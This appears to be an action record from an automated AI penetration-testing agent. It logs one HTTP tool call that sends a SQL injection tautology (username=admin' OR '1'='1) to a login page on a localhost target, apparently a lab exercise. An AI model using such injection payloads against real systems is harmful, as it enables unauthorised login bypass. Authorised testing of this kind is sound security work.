# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when returns status+cookie+body to compare with previous variants","directly_call_identifier":"sqli_or_tautology_3","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"admin","method":"POST","post-params":"username=admin' OR '1'='1\u0026password=1","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32797/index.php"},"identifier":"sqli_or_variant3","next_movements":[{"id":"test_sqli_variant_3","op":"done"}],"server_name":"http://127.0.0.1:32797"}
```

